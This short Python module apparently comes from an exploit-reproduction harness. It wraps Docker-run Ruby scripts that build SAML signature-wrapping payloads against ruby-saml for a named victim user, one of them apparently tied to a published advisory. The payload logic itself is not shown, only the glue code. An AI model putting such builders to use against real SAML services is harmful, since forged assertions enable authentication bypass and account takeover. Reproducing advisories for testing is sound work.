"""Advisory-exact SAML signature-manipulation payload builders for ruby-saml.
Canonicalization/digest are done with Nokogiri (the library ruby-saml uses) inside a container so the digest
matches byte-for-byte; the Python side only shuttles the XML."""
import os, subprocess, tempfile
HERE = os.path.dirname(os.path.abspath(__file__))
BUILDER_IMG = os.environ.get('RS_BUILDER_IMG', 'msc-runa34-sp:1.16.0')

def _run_builder(script, xml, victim):
    with tempfile.NamedTemporaryFile('w', suffix='.xml', dir='/tmp', delete=False) as f:
        f.write(xml); inp = f.name
    try:
        r = subprocess.run(['docker', 'run', '--rm', '-e', f'VICTIM={victim}',
                            '-v', f'{os.path.join(HERE, script)}:/b.rb:ro', '-v', f'{inp}:/in.xml:ro',
                            BUILDER_IMG, 'ruby', '/b.rb'], capture_output=True, text=True, timeout=60)
        if r.returncode != 0:
            raise RuntimeError('builder failed: ' + r.stderr[-400:])
        return r.stdout
    finally:
        os.unlink(inp)

def wrap45409(xml, victim):
    return _run_builder('build45409.rb', xml, victim)

def wrapdiff(xml, victim):
    return _run_builder('build_wrapdiff.rb', xml, victim)
